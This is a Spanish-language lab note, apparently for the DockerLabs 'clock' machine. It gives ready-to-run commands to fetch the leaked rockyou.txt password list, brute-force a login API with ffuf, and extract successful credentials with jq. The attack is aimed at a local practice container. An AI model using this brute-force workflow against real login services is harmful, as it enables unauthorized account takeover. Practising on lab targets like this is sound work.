


---

# 1. Descargar rockyou.txt en macOS

SecLists **no incluye rockyou.txt completo** (por su peso, ~133MB), así que hay que descargarlo aparte.


```bash
mkdir -p ~/wordlists
cd ~/wordlists
curl -L -o rockyou.txt.tar.gz "https://raw.githubusercontent.com/zacheller/rockyou/master/rockyou.txt.tar.gz"
tar -xzf rockyou.txt.tar.gz
```

### Verificar la descarga

bash

```bash
file rockyou.txt.tar.gz     # debe decir "gzip compressed data"
wc -l rockyou.txt           # debe dar ~14,344,391 líneas
ls -lh rockyou.txt          # debe pesar ~133 MB
```

### Ajustar permisos si hace falta

bash

```bash
chmod 644 rockyou.txt
```

---

## 2. Comando ffuf — Brute force de login

Ataque de fuerza bruta contra un endpoint de login tipo API REST, probando combinaciones de usuario/password con dos wordlists simultáneas (`PASS` y `USER` como placeholders).

bash

```bash
ffuf -w ~/wordlists/rockyou.txt:PASS \
     -w usuarios_validos.txt:USER \
     -X POST \
     -H "Content-Type: application/json" \
     -d '{"username":"USER","password":"PASS"}' \
     -u http://172.17.0.2:3000/api/login \
     -fr "Usuario o contraseña incorrectos" \
     -t 20 \
     -rate 100 \
     -s \
     -o resultados_bruteforce.json -of json
```

### Desglose de flags

|Flag|Función|
|---|---|
|`-w archivo:PLACEHOLDER`|Wordlist asociada a un placeholder específico en la petición|
|`-X POST`|Método HTTP|
|`-H`|Header custom (Content-Type JSON)|
|`-d`|Body de la petición con los placeholders|
|`-u`|URL objetivo|
|`-fr`|Filtra (oculta) respuestas que contengan ese texto — usado para descartar los intentos fallidos|
|`-t 20`|20 threads concurrentes|
|`-rate 100`|Límite de 100 requests/segundo (evita saturar el objetivo)|
|`-s`|Modo silencioso (solo muestra resultados relevantes)|
|`-o archivo.json -of json`|Guarda resultados en formato JSON|

---

## 3. Parsear resultados con jq

Una vez que ffuf guarda los resultados en JSON, se puede extraer la info relevante (duración de la respuesta + input probado) filtrando por los que dieron `PASS` (éxito):

bash

```bash
jq -r '.results[] | "\(.duration/1000000)\t\(.input.clear)"' resultados_bruteforce.json | grep PASS
```

Esto imprime: duración en ms + las credenciales que causaron una respuesta distinta al mensaje de error filtrado (es decir, probable login exitoso).

---

## 4. Notas / Troubleshooting

- El contenedor Docker (`DockerLabs/clock`) corre en la IP interna `172.17.0.2`, típica de la red bridge de Docker.
- Si el ataque corre desde el host Mac y el target está dentro de un contenedor, confirmar que el puerto esté expuesto (`-p 3000:3000` al levantar el contenedor).
- Ajustar `-rate` si el servidor empieza a rechazar conexiones (rate limiting del lado del target).

---

## Referencias

- [ffuf GitHub](https://github.com/ffuf/ffuf)
- [SecLists](https://github.com/danielmiessler/SecLists)
- [rockyou.txt mirror usado](https://github.com/zacheller/rockyou)


# 🔐 ~/wordlists/rockyou.txt

| Métrica | Valor |
|---|---|
| Líneas | **14.344.391** (~14.3M) |
| Tamaño | **133 MB** |
| Origen | RockYou leak 2009 |
| Inicio | `123456`, `12345`, `123456789`, `password`, `iloveyou` |

**Comparativa con SecLists**

| Archivo                             | Líneas    | Tamaño     |
| ----------------------------------- | --------- | ---------- |
| `xato-net-10-million-passwords.txt` | 5.1M      | 46 MB      |
| `Pwdb_top-10000000.txt`             | 10M       | 90 MB      |
| **`rockyou.txt`**                   | **14.3M** | **133 MB** |

❌ No es el mismo que ningún archivo de SecLists. Es el rockyou original.

**Clasificación:** 🐢 Pesado extremo — ~40h a 100 req/s (1 wordlist)

**Fragmentos recomendados**

```bash
head -n 10 ~/wordlists/rockyou.txt > ~/wordlists/rockyou-10.txt
head -n 1000 ~/wordlists/rockyou.txt > ~/wordlists/rockyou-1000.txt
head -n 100000 ~/wordlists/rockyou.txt > ~/wordlists/rockyou-100000.txt
Archivo
rockyou-10.txt
rockyou-1000.txt
rockyou-10000.txt
rockyou-100000.txt
rockyou.txt
```